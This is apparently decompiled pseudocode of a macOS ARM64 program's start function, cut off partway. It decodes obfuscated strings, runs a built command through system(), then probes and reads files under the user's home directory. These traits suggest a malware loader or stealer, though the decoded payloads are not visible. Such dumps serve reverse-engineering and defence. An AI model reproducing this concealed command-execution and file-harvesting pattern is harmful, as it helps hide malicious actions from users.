__int64 start()
{
  __int64 v0; // x19
  _OWORD *v1; // x20
  int *v2; // x8
  __int64 v3; // x12
  __int64 v4; // x13
  __int64 v5; // x16
  __int64 v6; // x17
  int v7; // w15
  int v8; // w0
  int v9; // w1
  _OWORD *v10; // x0
  __int128 v11; // q1
  __int128 v12; // q1
  __int128 v13; // q1
  __int128 v14; // q1
  _BYTE *v15; // x20
  int *v16; // x8
  __int64 v17; // x9
  __int64 v18; // x13
  __int64 v19; // x14
  __int64 v20; // x0
  __int64 v21; // x17
  int v22; // w16
  int v23; // w1
  int v24; // w2
  _QWORD *v25; // x0
  _QWORD *v26; // x0
  void **v27; // x0
  __int64 v28; // x19
  _OWORD *v29; // x20
  _OWORD *v30; // x0
  __int128 v31; // q1
  __int64 v32; // x0
  _QWORD *v33; // x0
  _QWORD *v34; // x20
  _OWORD *v35; // x0
  __int64 v36; // x0
  _QWORD *v37; // x0
  __int64 v38; // x0
  _QWORD *v39; // x0
  _OWORD *v40; // x0
  __int64 v41; // x0
  char *v42; // x20
  int *v43; // x8
  __int64 v44; // x9
  __int64 v45; // x13
  __int64 v46; // x14
  __int64 v47; // x0
  __int64 v48; // x17
  int v49; // w16
  int v50; // w1
  int v51; // w2
  _OWORD *v52; // x0
  __int128 v53; // q1
  __int128 v54; // q1
  __int128 v55; // q0
  __int128 v56; // q0
  __int64 v57; // x0
  _QWORD *v58; // x0
  _QWORD *v59; // x20
  int *v60; // x8
  __int64 v61; // x9
  __int64 v62; // x13
  __int64 v63; // x14
  __int64 v64; // x0
  __int64 v65; // x17
  int v66; // w16
  int v67; // w1
  int v68; // w2
  _OWORD *v69; // x0
  __int128 v70; // q1
  __int128 v71; // q1
  __int128 v72; // q0
  _QWORD *v73; // x0
  __int128 *v74; // x0
  __int64 v75; // x0
  _QWORD *v76; // x0
  _QWORD *v77; // x0
  __int128 *v78; // x0
  _QWORD *v79; // x0
  _QWORD *v80; // x0
  _OWORD *v81; // x0
  _QWORD *v82; // x0
  _QWORD *v83; // x0
  _QWORD *v84; // x0
  __int64 v85; // x0
  _QWORD *v86; // x0
  __int128 *v87; // x0
  __int64 v88; // x0
  _QWORD *v89; // x0
  uid_t v90; // w0
  char *pw_dir; // x20
  size_t v92; // x0
  size_t v93; // x19
  void **p_dst; // x21
  size_t v95; // x22
  int v96; // w23
  size_t v97; // x19
  int v98; // w24
  size_t v99; // x20
  unsigned __int64 v100; // x25
  size_t v101; // x22
  char *v102; // x21
  void **v103; // x1
  char *v104; // x21
  void **v105; // x1
  int v106; // w24
  size_t v107; // x20
  unsigned __int64 v108; // x25
  size_t v109; // x22
  char *v110; // x21
  void **v111; // x1
  char *v112; // x21
  void **v113; // x1
  int v114; // w24
  size_t v115; // x20
  unsigned __int64 v116; // x25
  size_t v117; // x22
  char *v118; // x21
  void **v119; // x1
  char *v120; // x19
  void **v121; // x1
  const char *v122; // x0
  __int64 v123; // x0
  const std::locale::facet *v124; // x0
  __int64 v125; // x19
  size_t v126; // x9
  int v127; // w10
  __int64 v129; // x9
  int v130; // w9
  _BOOL4 v132; // w19
  _BOOL4 v133; // w8
  __int64 v134; // x0
  const char *v135; // x0
  std::string *v136; // x0
  int v137; // w28
  size_t v138; // x22
  int v139; // w27
  size_t v140; // x21
  unsigned __int64 v141; // x19
  size_t v142; // x24
  char *p_str; // x23
  void **v144; // x1
  char *v145; // x22
  const void *v146; // x1
  std::string *v147; // x0
  __int128 v148; // q0
  std::string::size_type size; // x21
  std::string::size_type v150; // x10
  int v151; // w11
  int v153; // w10
  size_t v155; // x24
  std::string::size_type v156; // x23
  std::string::size_type v157; // x19
  unsigned __int64 v158; // x21
  unsigned __int64 v159; // x27
  size_t v160; // x26
  char *v161; // x25
  const void *v162; // x1
  char *v163; // x24
  std::string *p_i; // x1
  std::string *v165; // x0
  __int128 v166; // q0
  std::string::size_type v167; // x25
  std::string::size_type v168; // x19
  std::string::size_type v169; // x24
  unsigned __int64 v170; // x9
  std::string *v171; // x26
  std::string *v172; // x0
  void **v173; // x1
  unsigned __int64 v174; // x10
  std::string *v175; // x23
  void **v176; // x1
  void **v177; // x10
  unsigned __int64 v178; // x27
  std::string::size_type v179; // x8
  unsigned __int8 *v180; // x8
  unsigned __int8 *v181; // x10
  int v182; // w11
  int v183; // t1
  std::string *v184; // x13
  std::string *v185; // x9
  unsigned __int8 *v186; // x14
  char *v187; // x15
  unsigned __int8 *v188; // x16
  int v189; // w17
  int v190; // t1
  int v191; // t1
  bool v192; // zf
  void **v193; // x9
  unsigned __int64 v194; // x27
  std::string::size_type v195; // x8
  unsigned __int8 *v196; // x8
  unsigned __int8 *v197; // x9
  int v198; // w11
  int v199; // t1
  std::string *v200; // x13
  std::string *v201; // x10
  unsigned __int8 *v202; // x14
  char *v203; // x15
  unsigned __int8 *v204; // x16
  int v205; // w17
  int v206; // t1
  int v207; // t1
  int v208; // w26
  size_t v209; // x23
  int v210; // w21
  size_t v211; // x19
  unsigned __int64 v212; // x27
  size_t v213; // x25
  char *v214; // x24
  bool v215; // zf
  int v216; // w19
  unsigned __int64 v217; // x23
  void *v218; // x24
  size_t v219; // x25
  void **v220; // x0
  __int64 v221; // x0
  const void *v222; // x1
  char *v223; // x23
  const void *v224; // x1
  const char *v225; // x0
  int v226; // w26
  size_t v227; // x23
  int v228; // w21
  size_t v229; // x19
  unsigned __int64 v230; // x27
  size_t v231; // x25
  char *v232; // x24
  const void *v233; // x1
  char *v234; // x23
  const void *v235; // x1
  const char *v236; // x0
  int v237; // w26
  size_t v238; // x23
  int v239; // w21
  size_t v240; // x19
  unsigned __int64 v241; // x27
  size_t v242; // x25
  char *v243; // x24
  const void *v244; // x1
  char *v245; // x23
  const void *v246; // x1
  const char *v247; // x0
  unsigned __int64 v248; // x23
  void *v249; // x24
  size_t v250; // x25
  void **v251; // x0
  __int64 v252; // x0
  _BOOL4 v254; // [xsp+4h] [xbp-73Ch]
  void *v255[2]; // [xsp+8h] [xbp-738h] BYREF
  char v256; // [xsp+1Fh] [xbp-721h]
  void *v257; // [xsp+20h] [xbp-720h] BYREF
  size_t v258; // [xsp+28h] [xbp-718h]
  signed __int64 v259; // [xsp+30h] [xbp-710h]
  std::string __str; // [xsp+38h] [xbp-708h] BYREF
  std::string i; // [xsp+50h] [xbp-6F0h] BYREF
  void *v262; // [xsp+68h] [xbp-6D8h] BYREF
  size_t v263; // [xsp+70h] [xbp-6D0h]
  __int64 v264; // [xsp+78h] [xbp-6C8h]
  void *v265; // [xsp+80h] [xbp-6C0h] BYREF
  size_t v266; // [xsp+88h] [xbp-6B8h]
  signed __int64 v267; // [xsp+90h] [xbp-6B0h]
  void *v268; // [xsp+98h] [xbp-6A8h] BYREF
  size_t v269; // [xsp+A0h] [xbp-6A0h]
  signed __int64 v270; // [xsp+A8h] [xbp-698h]
  void *v271; // [xsp+B0h] [xbp-690h] BYREF
  size_t v272; // [xsp+B8h] [xbp-688h]
  signed __int64 v273; // [xsp+C0h] [xbp-680h]
  void **__dst; // [xsp+C8h] [xbp-678h] BYREF
  size_t v275; // [xsp+D0h] [xbp-670h]
  signed __int64 v276; // [xsp+D8h] [xbp-668h]
  void *v277; // [xsp+E0h] [xbp-660h] BYREF
  size_t v278; // [xsp+E8h] [xbp-658h]
  unsigned __int8 v279; // [xsp+F7h] [xbp-649h]
  void *v280[2]; // [xsp+F8h] [xbp-648h] BYREF
  char v281; // [xsp+10Fh] [xbp-631h]
  __int128 v282; // [xsp+110h] [xbp-630h] BYREF
  char v283; // [xsp+120h] [xbp-620h]
  char v284; // [xsp+127h] [xbp-619h]
  void *v285[2]; // [xsp+128h] [xbp-618h] BYREF
  unsigned __int8 v286; // [xsp+13Fh] [xbp-601h]
  void *v287[2]; // [xsp+140h] [xbp-600h] BYREF
  char v288; // [xsp+157h] [xbp-5E9h]
  void *v289; // [xsp+158h] [xbp-5E8h] BYREF
  char v290[15]; // [xsp+160h] [xbp-5E0h] BYREF
  char v291; // [xsp+16Fh] [xbp-5D1h]
  void *v292[2]; // [xsp+170h] [xbp-5D0h] BYREF
  unsigned __int8 v293; // [xsp+187h] [xbp-5B9h]
  void *v294[2]; // [xsp+188h] [xbp-5B8h] BYREF
  char v295; // [xsp+19Fh] [xbp-5A1h]
  _BYTE v296[22]; // [xsp+1A0h] [xbp-5A0h] BYREF
  __int16 v297; // [xsp+1B6h] [xbp-58Ah]
  void *v298[2]; // [xsp+1C0h] [xbp-580h] BYREF
  unsigned __int8 v299; // [xsp+1D7h] [xbp-569h]
  void *v300[2]; // [xsp+1D8h] [xbp-568h] BYREF
  char v301; // [xsp+1EFh] [xbp-551h]
  __int128 v302; // [xsp+1F0h] [xbp-550h] BYREF
  char v303[16]; // [xsp+200h] [xbp-540h] BYREF
  void *v304[2]; // [xsp+210h] [xbp-530h] BYREF
  unsigned __int8 v305; // [xsp+227h] [xbp-519h]
  void *v306[2]; // [xsp+228h] [xbp-518h] BYREF
  char v307; // [xsp+23Fh] [xbp-501h]
  __int128 v308; // [xsp+240h] [xbp-500h] BYREF
  char v309; // [xsp+250h] [xbp-4F0h]
  char v310; // [xsp+257h] [xbp-4E9h]
  void *v311; // [xsp+260h] [xbp-4E0h] BYREF
  size_t v312; // [xsp+268h] [xbp-4D8h]
  char v313; // [xsp+277h] [xbp-4C9h]
  void *v314[2]; // [xsp+278h] [xbp-4C8h] BYREF
  char v315; // [xsp+28Fh] [xbp-4B1h]
  void *v316; // [xsp+290h] [xbp-4B0h] BYREF
  __int128 v317; // [xsp+298h] [xbp-4A8h]
  void *v318[2]; // [xsp+2A8h] [xbp-498h] BYREF
  unsigned __int8 v319; // [xsp+2BFh] [xbp-481h]
  void *v320[2]; // [xsp+2C0h] [xbp-480h] BYREF
  char v321; // [xsp+2D7h] [xbp-469h]
  void *v322; // [xsp+2D8h] [xbp-468h] BYREF
  __int128 v323; // [xsp+2E0h] [xbp-460h]
  void *v324[2]; // [xsp+2F0h] [xbp-450h] BYREF
  unsigned __int8 v325; // [xsp+307h] [xbp-439h]
  void *v326[2]; // [xsp+308h] [xbp-438h] BYREF
  char v327; // [xsp+31Fh] [xbp-421h]
  _BYTE v328[22]; // [xsp+320h] [xbp-420h] BYREF
  __int16 v329; // [xsp+336h] [xbp-40Ah]
  void *v330[2]; // [xsp+340h] [xbp-400h] BYREF
  unsigned __int8 v331; // [xsp+357h] [xbp-3E9h]
  void *v332[2]; // [xsp+358h] [xbp-3E8h] BYREF
  char v333; // [xsp+36Fh] [xbp-3D1h]
  void *v334; // [xsp+370h] [xbp-3D0h] BYREF
  char v335[15]; // [xsp+378h] [xbp-3C8h] BYREF
  char v336; // [xsp+387h] [xbp-3B9h]
  void *v337[2]; // [xsp+388h] [xbp-3B8h] BYREF
  unsigned __int8 v338; // [xsp+39Fh] [xbp-3A1h]
  void *v339[2]; // [xsp+3A0h] [xbp-3A0h] BYREF
  char v340; // [xsp+3B7h] [xbp-389h]
  void *v341; // [xsp+3B8h] [xbp-388h] BYREF
  __int128 v342; // [xsp+3C0h] [xbp-380h]
  void *v343; // [xsp+3D0h] [xbp-370h] BYREF
  char v344; // [xsp+3E7h] [xbp-359h]
  void *v345[2]; // [xsp+3E8h] [xbp-358h] BYREF
  char v346; // [xsp+3FFh] [xbp-341h]
  void *v347; // [xsp+400h] [xbp-340h] BYREF
  __int128 v348; // [xsp+408h] [xbp-338h]
  void *__p[2]; // [xsp+418h] [xbp-328h] BYREF
  char v350; // [xsp+42Fh] [xbp-311h]
  void *v351[2]; // [xsp+430h] [xbp-310h] BYREF
  char v352; // [xsp+447h] [xbp-2F9h]
  void *v353; // [xsp+448h] [xbp-2F8h] BYREF
  __int128 v354; // [xsp+450h] [xbp-2F0h]
  void *v355[2]; // [xsp+460h] [xbp-2E0h] BYREF
  char v356; // [xsp+477h] [xbp-2C9h]
  void *v357; // [xsp+478h] [xbp-2C8h] BYREF
  __int128 v358; // [xsp+480h] [xbp-2C0h]
  stat v359; // [xsp+490h] [xbp-2B0h] BYREF
  __int64 v360; // [xsp+638h] [xbp-108h] BYREF

  ((void (*)(void))sub_100001280)();
  v0 = 128;
  v1 = operator new(0x80u);
  *v1 = 0u;
  v1[1] = 0u;
  v1[2] = 0u;
  v1[3] = 0u;
  v1[4] = 0u;
  v1[5] = 0u;
  v2 = (int *)&unk_1000060F0;
  v1[6] = 0u;
  v1[7] = 0u;
  do
  {
    v3 = *(v2 - 2);
    v4 = *(v2 - 1);
    v5 = *v2;
    v6 = v2[1];
    v2 += 4;
    v7 = (dword_100005AE8[v4] - dword_100005EE8[v4]) ^ dword_100005CE8[v4];
    v8 = (dword_100005AE8[v5] - dword_100005EE8[v5]) ^ dword_100005CE8[v5];
    v9 = (dword_100005AE8[v6] - dword_100005EE8[v6]) ^ dword_100005CE8[v6];
    *((_BYTE *)v1 + v3) = (LOBYTE(dword_100005AE8[v3]) - LOBYTE(dword_100005EE8[v3])) ^ dword_100005CE8[v3];
    *((_BYTE *)v1 + v4) = v7;
    *((_BYTE *)v1 + v5) = v8;
    *((_BYTE *)v1 + v6) = v9;
    v0 -= 4;
  }
  while ( v0 );
  v10 = operator new(0x88u);
  v357 = v10;
  v358 = xmmword_100005A00;
  v11 = v1[5];
  v10[4] = v1[4];
  v10[5] = v11;
  v12 = v1[7];
  v10[6] = v1[6];
  v10[7] = v12;
  v13 = v1[1];
  *v10 = *v1;
  v10[1] = v13;
  v14 = v1[3];
  v10[2] = v1[2];
  v10[3] = v14;
  *((_BYTE *)v10 + 128) = 0;
  operator delete(v1);
  ((void (*)(void))sub_100001280)();
  sub_10000096C(v355, &v357);
  v15 = operator new(0x596u);
  bzero(v15, 0x596u);
  v16 = (int *)&unk_10000B4D8;
  v17 = 1428;
  do
  {
    v18 = *(v16 - 2);
    v19 = *(v16 - 1);
    v21 = *v16;
    v20 = v16[1];
    v16 += 4;
    v22 = (dword_1000071C8[v19] - dword_100009E78[v19]) ^ dword_100008820[v19];
    v23 = (dword_1000071C8[v21] - dword_100009E78[v21]) ^ dword_100008820[v21];
    v24 = (dword_1000071C8[v20] - dword_100009E78[v20]) ^ dword_100008820[v20];
    v15[v18] = (LOBYTE(dword_1000071C8[v18]) - LOBYTE(dword_100009E78[v18])) ^ dword_100008820[v18];
    v15[v19] = v22;
    v15[v21] = v23;
    v15[v20] = v24;
    v17 -= 4;
  }
  while ( v17 );
  v15[1015] = 48;
  v15[230] = 52;
  v353 = operator new(0x598u);
  v354 = xmmword_100005A90;
  memcpy(v353, v15, 0x596u);
  *((_BYTE *)v353 + 1430) = 0;
  operator delete(v15);
  ((void (*)(void))sub_100001280)();
  v25 = sub_10000096C(v351, &v353);
  sub_100001280(v25);
  v26 = sub_100000850(__p, v351, v355);
  sub_100001280(v26);
  if ( v350 >= 0 )
    v27 = __p;
  else
    v27 = (void **)__p[0];
  if ( (system((const char *)v27) & 0xFF00) == 0 )
  {
    v29 = operator new(0x24u);
    *v29 = 0u;
    v29[1] = 0u;
    qmemcpy(v29, "50492d3f6e434d4f472a6223517a62445428", 36);
    v30 = operator new(0x28u);
    v347 = v30;
    v348 = xmmword_100005A70;
    v31 = v29[1];
    *v30 = *v29;
    v30[1] = v31;
    *((_DWORD *)v30 + 8) = *((_DWORD *)v29 + 8);
    *((_BYTE *)v30 + 36) = 0;
    operator delete(v29);
    sub_100001280(v32);
    v33 = sub_10000096C(v345, &v347);
    sub_100001280(v33);
    sub_100000850(&v343, v345, v355);
    v34 = operator new(0x1Cu);
    *v34 = 0;
    qmemcpy(v34, "50634c786e727763512a6c3f6570", 28);
    v35 = operator new(0x20u);
    v341 = v35;
    v342 = xmmword_100005A60;
    *v35 = *(_OWORD *)v34;
    *(_OWORD *)((char *)v35 + 12) = *(_OWORD *)((char *)v34 + 12);
    *((_BYTE *)v35 + 28) = 0;
    operator delete(v34);
    sub_100001280(v36);
    sub_10000096C(v339, &v341);
    sub_100000850(v337, v339, v355);
    v37 = operator new(0xCu);
    qmemcpy(v37, "50634c426529", 12);
    v336 = 12;
    v334 = (void *)*v37;
    strcpy(v335, "6529");
    operator delete(v37);
    sub_100001280(v38);
    v39 = sub_10000096C(v332, &v334);
    sub_100001280(v39);
    sub_100000850(v330, v332, v355);
    v40 = operator new(0x16u);
    qmemcpy(v40, "50634c5965243e28654b58", 22);
    *(_OWORD *)v328 = *v40;
    *(_QWORD *)&v328[14] = *(_QWORD *)((char *)v40 + 14);
    v329 = 5632;
    operator delete(v40);
    sub_100001280(v41);
    sub_10000096C(v326, v328);
    sub_100000850(v324, v326, v355);
    v42 = (char *)operator new(0x86u);
    *(_QWORD *)(v42 + 126) = 0;
    *((_OWORD *)v42 + 6) = 0u;
    *((_OWORD *)v42 + 7) = 0u;
    v43 = (int *)&unk_100006938;
    *((_OWORD *)v42 + 4) = 0u;
    *((_OWORD *)v42 + 5) = 0u;
    v44 = 132;
    *((_OWORD *)v42 + 2) = 0u;
    *((_OWORD *)v42 + 3) = 0u;
    *(_OWORD *)v42 = 0u;
    *((_OWORD *)v42 + 1) = 0u;
    do
    {
      v45 = *(v43 - 2);
      v46 = *(v43 - 1);
      v48 = *v43;
      v47 = v43[1];
      v43 += 4;
      v49 = (dword_1000062E8[v46] - dword_100006718[v46]) ^ dword_100006500[v46];
      v50 = (dword_1000062E8[v48] - dword_100006718[v48]) ^ dword_100006500[v48];
      v51 = (dword_1000062E8[v47] - dword_100006718[v47]) ^ dword_100006500[v47];
      v42[v45] = (LOBYTE(dword_1000062E8[v45]) - LOBYTE(dword_100006718[v45])) ^ dword_100006500[v45];
      v42[v46] = v49;
      v42[v48] = v50;
      v42[v47] = v51;
      v44 -= 4;
    }
    while ( v44 );
    v42[127] = 51;
    v42[51] = 53;
    v52 = operator new(0x88u);
    v322 = v52;
    v323 = xmmword_100005A10;
    v53 = *((_OWORD *)v42 + 7);
    v52[6] = *((_OWORD *)v42 + 6);
    v52[7] = v53;
    *(_QWORD *)((char *)v52 + 126) = *(_QWORD *)(v42 + 126);
    v54 = *((_OWORD *)v42 + 3);
    v52[2] = *((_OWORD *)v42 + 2);
    v52[3] = v54;
    v55 = *((_OWORD *)v42 + 5);
    v52[4] = *((_OWORD *)v42 + 4);
    v52[5] = v55;
    v56 = *((_OWORD *)v42 + 1);
    *v52 = *(_OWORD *)v42;
    v52[1] = v56;
    *((_BYTE *)v52 + 134) = 0;
    operator delete(v42);
    sub_100001280(v57);
    v58 = sub_10000096C(v320, &v322);
    sub_100001280(v58);
    sub_100000850(v318, v320, v355);
    v59 = operator new(0x68u);
    v59[12] = 0;
    *((_OWORD *)v59 + 4) = 0u;
    *((_OWORD *)v59 + 5) = 0u;
    *((_OWORD *)v59 + 2) = 0u;
    *((_OWORD *)v59 + 3) = 0u;
    v60 = (int *)&unk_100007030;
    v61 = 104;
    *(_OWORD *)v59 = 0u;
    *((_OWORD *)v59 + 1) = 0u;
    do
    {
      v62 = *(v60 - 2);
      v63 = *(v60 - 1);
      v65 = *v60;
      v64 = v60[1];
      v60 += 4;
      v66 = (dword_100006B48[v63] - dword_100006E88[v63]) ^ dword_100006CE8[v63];
      v67 = (dword_100006B48[v65] - dword_100006E88[v65]) ^ dword_100006CE8[v65];
      v68 = (dword_100006B48[v64] - dword_100006E88[v64]) ^ dword_100006CE8[v64];
      *((_BYTE *)v59 + v62) = (LOBYTE(dword_100006B48[v62]) - LOBYTE(dword_100006E88[v62])) ^ dword_100006CE8[v62];
      *((_BYTE *)v59 + v63) = v66;
      *((_BYTE *)v59 + v65) = v67;
      *((_BYTE *)v59 + v64) = v68;
      v61 -= 4;
    }
    while ( v61 );
    v69 = operator new(0x70u);
    v316 = v69;
    v317 = xmmword_100005A20;
    v70 = *((_OWORD *)v59 + 5);
    v69[4] = *((_OWORD *)v59 + 4);
    v69[5] = v70;
    *((_QWORD *)v69 + 12) = v59[12];
    v71 = *((_OWORD *)v59 + 1);
    *v69 = *(_OWORD *)v59;
    v69[1] = v71;
    v72 = *((_OWORD *)v59 + 3);
    v69[2] = *((_OWORD *)v59 + 2);
    v69[3] = v72;
    *((_BYTE *)v69 + 104) = 0;
    operator delete(v59);
    sub_10000096C(v314, &v316);
    v73 = sub_100000850(&v311, v314, v355);
    sub_100001280(v73);
    v74 = (__int128 *)operator new(0x10u);
    *v74 = xmmword_100005A40;
    v310 = 16;
    v308 = *v74;
    v309 = 0;
    operator delete(v74);
    sub_100001280(v75);
    v76 = sub_10000096C(v306, &v308);
    sub_100001280(v76);
    v77 = sub_100000850(v304, v306, v355);
    sub_100001280(v77);
    v78 = (__int128 *)operator new(0x14u);
    qmemcpy(v78, "6e2a772865246c232b28", 20);
    v303[7] = 20;
    v302 = *v78;
    strcpy(v303, "2b28");
    operator delete(v78);
    v79 = sub_10000096C(v300, &v302);
    sub_100001280(v79);
    v80 = sub_100000850(v298, v300, v355);
    sub_100001280(v80);
    v81 = operator new(0x16u);
    qmemcpy(v81, "654b45394749772365366d", 22);
    *(_OWORD *)v296 = *v81;
    *(_QWORD *)&v296[14] = *(_QWORD *)((char *)v81 + 14);
    v297 = 5632;
    operator delete(v81);
    v82 = sub_10000096C(v294, v296);
    sub_100001280(v82);
    v83 = sub_100000850(v292, v294, v355);
    sub_100001280(v83);
    v84 = operator new(0xCu);
    qmemcpy(v84, "6e7a624f6528", 12);
    v291 = 12;
    v289 = (void *)*v84;
    strcpy(v290, "6528");
    operator delete(v84);
    sub_100001280(v85);
    sub_10000096C(v287, &v289);
    v86 = sub_100000850(v285, v287, v355);
    sub_100001280(v86);
    v87 = (__int128 *)operator new(0x10u);
    *v87 = xmmword_100005A80;
    v284 = 16;
    v282 = *v87;
    v283 = 0;
    operator delete(v87);
    sub_100001280(v88);
    sub_10000096C(v280, &v282);
    v89 = sub_100000850(&v277, v280, v355);
    sub_100001280(v89);
    v90 = getuid();
    pw_dir = getpwuid(v90)->pw_dir;
    v92 = strlen(pw_dir);
    if ( v92 > 0x7FFFFFFFFFFFFFF7LL )
      sub_1000049BC(&__dst);
    v93 = v92;
    if ( v92 >= 0x17 )
    {
      if ( (v92 | 7) == 0x17 )
        v95 = 25;
      else
        v95 = (v92 | 7) + 1;
      p_dst = (void **)operator new(v95);
      v275 = v93;
      v276 = v95 | 0x8000000000000000LL;
      __dst = p_dst;
    }
    else
    {
      HIBYTE(v276) = v92;
      p_dst = (void **)&__dst;
      if ( !v92 )
      {
LABEL_28:
        *((_BYTE *)p_dst + v93) = 0;
        v96 = SHIBYTE(v276);
        if ( v276 >= 0 )
          v97 = HIBYTE(v276);
        else
          v97 = v275;
        v98 = (char)v338;
        if ( (v338 & 0x80u) == 0 )
          v99 = v338;
        else
          v99 = (size_t)v337[1];
        v100 = v99 + v97;
        if ( v99 + v97 > 0x7FFFFFFFFFFFFFF7LL )
          sub_1000049BC(&v271);
        if ( v100 <= 0x16 )
        {
          v272 = 0;
          v273 = 0;
          v271 = nullptr;
          v102 = (char *)&v271;
          HIBYTE(v273) = v99 + v97;
          if ( !v97 )
            goto LABEL_46;
        }
        else
        {
          if ( (v100 | 7) == 0x17 )
            v101 = 25;
          else
            v101 = (v100 | 7) + 1;
          v102 = (char *)operator new(v101);
          v272 = v99 + v97;
          v273 = v101 | 0x8000000000000000LL;
          v271 = v102;
          if ( !v97 )
          {
LABEL_46:
            v104 = &v102[v97];
            if ( v99 )
            {
              if ( v98 >= 0 )
                v105 = v337;
              else
                v105 = (void **)v337[0];
              memmove(v104, v105, v99);
            }
            v104[v99] = 0;
            v106 = (char)v331;
            if ( (v331 & 0x80u) == 0 )
              v107 = v331;
            else
              v107 = (size_t)v330[1];
            v108 = v107 + v97;
            if ( v107 + v97 > 0x7FFFFFFFFFFFFFF7LL )
              sub_1000049BC(&v268);
            if ( v108 <= 0x16 )
            {
              v269 = 0;
              v270 = 0;
              v268 = nullptr;
              v110 = (char *)&v268;
              HIBYTE(v270) = v107 + v97;
              if ( !v97 )
                goto LABEL_66;
            }
            else
            {
              if ( (v108 | 7) == 0x17 )
                v109 = 25;
              else
                v109 = (v108 | 7) + 1;
              v110 = (char *)operator new(v109);
              v269 = v107 + v97;
              v270 = v109 | 0x8000000000000000LL;
              v268 = v110;
              if ( !v97 )
              {
LABEL_66:
                v112 = &v110[v97];
                if ( v107 )
                {
                  if ( v106 >= 0 )
                    v113 = v330;
                  else
                    v113 = (void **)v330[0];
                  memmove(v112, v113, v107);
                }
                v112[v107] = 0;
                v114 = (char)v325;
                if ( (v325 & 0x80u) == 0 )
                  v115 = v325;
                else
                  v115 = (size_t)v324[1];
                v116 = v115 + v97;
                if ( v115 + v97 > 0x7FFFFFFFFFFFFFF7LL )
                  sub_1000049BC(&v265);
                if ( v116 <= 0x16 )
                {
                  v266 = 0;
                  v267 = 0;
                  v265 = nullptr;
                  v118 = (char *)&v265;
                  HIBYTE(v267) = v115 + v97;
                  if ( !v97 )
                    goto LABEL_86;
                }
                else
                {
                  if ( (v116 | 7) == 0x17 )
                    v117 = 25;
                  else
                    v117 = (v116 | 7) + 1;
                  v118 = (char *)operator new(v117);
                  v266 = v115 + v97;
                  v267 = v117 | 0x8000000000000000LL;
                  v265 = v118;
                  if ( !v97 )
                  {
LABEL_86:
                    v120 = &v118[v97];
                    if ( v115 )
                    {
                      if ( v114 >= 0 )
                        v121 = v324;
                      else
                        v121 = (void **)v324[0];
                      memmove(v120, v121, v115);
                    }
                    v120[v115] = 0;
                    memset(&v359, 0, sizeof(v359));
                    if ( byte_100014017 >= 0 )
                      v122 = (const char *)&qword_100014000;
                    else
                      v122 = (const char *)qword_100014000;
                    if ( stat(v122, &v359) )
                    {
                      HIBYTE(v359.st_gid) = 0;
                      LOBYTE(v359.st_dev) = 0;
                      sub_100000EDC(&qword_100014000, &v359);
                      if ( SHIBYTE(v359.st_gid) < 0 )
                        operator delete(*(void **)&v359.st_dev);
                      v123 = atexit((void (*)(void))sub_100004974);
                      sub_100001280(v123);
                      v262 = nullptr;
                      v263 = 0;
                      v264 = 0;
                      sub_100000C70(&v359, &v271, 8);
                      if ( v359.st_qspare[1] )
                      {
                        std::ios_base::getloc((const std::ios_base *)((char *)&v359
                                                                    + *(_QWORD *)(*(_QWORD *)&v359.st_dev - 24LL)));
                        v124 = std::locale::use_facet((const std::locale *)&i, &std::ctype<char>::id);
                        v125 = ((__int64 (__fastcall *)(const std::locale::facet *, __int64))v124->__vftable[2].~facet_0)(
                                 v124,
                                 10);
                        std::locale::~locale((std::locale *)&i);
                        sub_100005384(&v359, &v262, v125);
                        if ( !std::filebuf::close(&v359.st_uid) )
                          std::ios_base::clear(
                            (std::ios_base *)((char *)&v359 + *(_QWORD *)(*(_QWORD *)&v359.st_dev - 24LL)),
                            *(_DWORD *)((char *)&v359.st_atimespec.tv_sec + *(_QWORD *)(*(_QWORD *)&v359.st_dev - 24LL))
                          | 4);
                        while ( 1 )
                        {
                          while ( 1 )
                          {
                            v126 = SHIBYTE(v264);
                            if ( (SHIBYTE(v264) & 0x8000000000000000LL) != 0 )
                              break;
                            if ( !HIBYTE(v264) )
                              goto LABEL_156;
                            v127 = *((unsigned __int8 *)&i.__r_.__value_.__r.__words[2] + SHIBYTE(v264) + 7);
                            if ( v127 != 10 && v127 != 13 )
                              goto LABEL_156;
                            v129 = SHIBYTE(v264) - 1LL;
                            --HIBYTE(v264);
                            *((_BYTE *)&v262 + v129) = 0;
                          }
                          if ( !v263 )
                            break;
                          v130 = (unsigned __int8)*((char *)v262 + v263 - 1);
                          if ( v130 != 10 && v130 != 13 )
                            break;
                          --v263;
                          *((_BYTE *)v262 + v263) = 0;
                        }
                        v126 = v263;
LABEL_156:
                        v132 = v126 != 0;
                        v133 = v126 == 0;
                      }
                      else
                      {
                        v132 = 0;
                        v133 = 1;
                      }
                      v254 = v133;
                      *(_QWORD *)&v359.st_dev = `VTT for'std::ifstream[0];
                      *(_QWORD *)((char *)&v359.st_dev + *(_QWORD *)(`VTT for'std::ifstream[0] - 24LL)) = `VTT for'std::ifstream[3];
                      std::filebuf::~filebuf(&v359.st_uid);
                      std::istream::~istream(&v359, &`VTT for'std::ifstream[1]);
                      v134 = std::ios::~ios(&v360);
                      if ( !v132 )
                      {
                        v28 = v254;
                        goto LABEL_477;
                      }
                      sub_100001280(v134);
                      memset(&i, 0, sizeof(i));
                      memset(&v359.st_uid, 0, 128);
                      if ( v270 >= 0 )
                        v135 = (const char *)&v268;
                      else
                        v135 = (const char *)v268;
                      *(_OWORD *)&v359.st_dev = 0u;
                      if ( stat(v135, &v359) || (unsigned int)sub_100000B8C(&v268) )
                      {
                        while ( 1 )
                        {
                          v137 = (char)v319;
                          if ( (v319 & 0x80u) == 0 )
                            v138 = v319;
                          else
                            v138 = (size_t)v318[1];
                          v139 = SHIBYTE(v264);
                          if ( v264 >= 0 )
                            v140 = HIBYTE(v264);
                          else
                            v140 = v263;
                          v141 = v140 + v138;
                          if ( v140 + v138 > 0x7FFFFFFFFFFFFFF7LL )
                            sub_1000049BC(&__str);
                          if ( v141 > 0x16 )
                            break;
                          memset(&__str, 0, sizeof(__str));
                          p_str = (char *)&__str;
                          *((_BYTE *)&__str.__r_.__value_.__s + 23) = v140 + v138;
                          if ( v138 )
                            goto LABEL_180;
LABEL_184:
                          v145 = &p_str[v138];
                          if ( v140 )
                          {
                            if ( v139 >= 0 )
                              v146 = &v262;
                            else
                              v146 = v262;
                            memmove(v145, v146, v140);
                          }
                          v145[v140] = 0;
                          v147 = std::string::append(&__str, "'");
                          v148 = *(_OWORD *)&v147->__r_.__value_.__l.__data_;
                          *(_QWORD *)&v359.st_uid = *((_QWORD *)&v147->__r_.__value_.__l + 2);
                          *(_OWORD *)&v359.st_dev = v148;
                          v147->__r_.__value_.__l.__size_ = 0;
                          v147->__r_.__value_.__r.__words[2] = 0;
